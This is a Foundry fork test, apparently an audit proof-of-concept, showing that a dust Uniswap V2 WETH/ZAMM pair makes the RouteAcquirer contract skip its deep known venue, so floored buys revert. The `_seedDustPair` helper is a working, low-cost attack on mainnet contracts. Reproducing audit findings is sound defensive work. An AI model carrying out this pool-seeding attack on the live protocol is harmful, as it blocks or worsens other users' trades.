// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/console2.sol";
import { ForkTestBase } from "./helpers/ForkTestBase.sol";
import { RouteAcquirer, IBestRouteQuoter } from "src/shared/RouteAcquirer.sol";
import { MainnetAddresses } from "script/MainnetAddresses.sol";
import { MainnetKnownVenues } from "./RouteAcquirerFork.t.sol";

/**
 * @title RouteAcquirerDustPreempt
 * @notice Audit proof (contracts/audits/2026-12-06-rotatable-acquisition.md, M-1): a pool the quoter
 *         can see, however shallow, outranks a token's known venue. ZAMM's known venue exists because
 *         the quoter finds no ZAMM route; anyone who seeds a dust Uniswap V2 WETH/ZAMM pair gives it
 *         one. The acquirer then dispatches into the dust pair, the router enforces the floor, and the
 *         acquisition reverts instead of buying through the deep known pool.
 *
 * @dev Fork-gated: `ForkTestBase.loadAddresses()` skips without `--fork-url`.
 *      Run: forge test --mp test/fork/RouteAcquirerDustPreempt.t.sol --fork-url $MAINNET_RPC_URL -vv
 */
contract RouteAcquirerDustPreemptTest is ForkTestBase {
    address constant ZAMM_TOKEN = 0xE9b1cFEA55BAA219e34301f2F31b9FD0921664ED;
    uint256 constant DEMO = 0.05 ether;
    uint24 constant UNI_FEE = 10000;
    int24 constant UNI_TICK = 200;

    RouteAcquirer acquirer;
    // The same known venues with no quoter: step 2 every time, so it reads what the known pool pays.
    RouteAcquirer knownOnly;
    address attacker = makeAddr("attacker");

    function setUp() public {
        loadAddresses();
        require(MainnetAddresses.ZQUOTER.code.length > 0, "canonical zQuoter has no code at this fork block");
        acquirer = new RouteAcquirer(
            MainnetAddresses.ZROUTER, MainnetAddresses.ZQUOTER, new MainnetKnownVenues().knownVenues()
        );
        knownOnly = new RouteAcquirer(MainnetAddresses.ZROUTER, address(0), new MainnetKnownVenues().knownVenues());
        vm.deal(address(this), 10 ether);
        vm.deal(attacker, 1 ether);
    }

    function _aggregateOut() internal view returns (uint256 out) {
        (bool ok, bytes memory reply) = MainnetAddresses.ZQUOTER
            .staticcall(abi.encodeCall(IBestRouteQuoter.getQuotes, (false, address(0), ZAMM_TOKEN, DEMO)));
        require(ok && reply.length >= 0xa0, "aggregate answers for ZAMM");
        (,,, out) = abi.decode(reply, (uint256, uint256, uint256, uint256));
    }

    /// @dev What the known venue delivers for DEMO right now, read by doing it and rolling back.
    function _knownVenueOut() internal returns (uint256 out) {
        uint256 snap = vm.snapshotState();
        out = knownOnly.acquireV4{ value: DEMO }(ZAMM_TOKEN, 1, UNI_FEE, UNI_TICK);
        vm.revertToState(snap);
    }

    /// @dev The attack: buy a little ZAMM, then open a WETH/ZAMM V2 pair holding dust of each.
    function _seedDustPair() internal returns (uint256 attackerCost) {
        vm.startPrank(attacker);
        uint256 got = acquirer.acquireV4{ value: 0.001 ether }(ZAMM_TOKEN, 1, UNI_FEE, UNI_TICK);
        IWETH9(WETH).deposit{ value: 1e12 }();
        address pair = IUniV2Factory(UNISWAP_V2_FACTORY).getPair(WETH, ZAMM_TOKEN);
        if (pair == address(0)) pair = IUniV2Factory(UNISWAP_V2_FACTORY).createPair(WETH, ZAMM_TOKEN);
        IERC20T(WETH).transfer(pair, 1e12);
        IERC20T(ZAMM_TOKEN).transfer(pair, got / 100);
        IUniV2Pair(pair).mint(attacker);
        vm.stopPrank();
        attackerCost = 0.001 ether + 1e12;
    }

    /// @notice Control: with no visible pool, the aggregate answers nothing and a buy floored at 95% of
    ///         the known venue's own output succeeds through the known venue.
    function test_control_knownVenueBuysAtTheFloor() public {
        assertEq(_aggregateOut(), 0, "precondition: the quoter sees no ZAMM route");
        uint256 floor = (_knownVenueOut() * 95) / 100;
        uint256 got = acquirer.acquireV4{ value: DEMO }(ZAMM_TOKEN, floor, UNI_FEE, UNI_TICK);
        assertGe(got, floor, "the known venue meets the floor");
    }

    /// @notice The attack: after a dust pair exists, the same buy at the same floor reverts, from both
    ///         vault-family entries, although the known venue would still meet the floor.
    function test_dustPair_preemptsTheKnownVenue() public {
        uint256 floor = (_knownVenueOut() * 95) / 100;

        uint256 cost = _seedDustPair();
        uint256 dustOut = _aggregateOut();
        assertGt(dustOut, 0, "the quoter now answers a ZAMM route");
        assertLt(dustOut, floor, "and that route is far under the floor");
        assertGe(_knownVenueOut(), floor, "the known venue still meets the floor");

        vm.expectRevert();
        acquirer.acquireV4{ value: DEMO }(ZAMM_TOKEN, floor, UNI_FEE, UNI_TICK);
        vm.expectRevert();
        acquirer.acquireVZ{ value: DEMO }(ZAMM_TOKEN, floor, 30);

        // Without a floor the acquirer does buy, and it buys the dust route, not the known pool.
        uint256 snap = vm.snapshotState();
        uint256 got = acquirer.acquireV4{ value: DEMO }(ZAMM_TOKEN, 1, UNI_FEE, UNI_TICK);
        assertLt(got, floor, "an unfloored buy goes through the dust pair");
        vm.revertToState(snap);

        console2.log("attacker cost (wei, recoverable LP aside):", cost);
        console2.log("dust route amountOut:", dustOut);
        console2.log("floor:", floor);
    }
}

interface IWETH9 {
    function deposit() external payable;
}

interface IERC20T {
    function transfer(address, uint256) external returns (bool);
}

interface IUniV2Factory {
    function getPair(address, address) external view returns (address);
    function createPair(address, address) external returns (address);
}

interface IUniV2Pair {
    function mint(address) external returns (uint256);
}
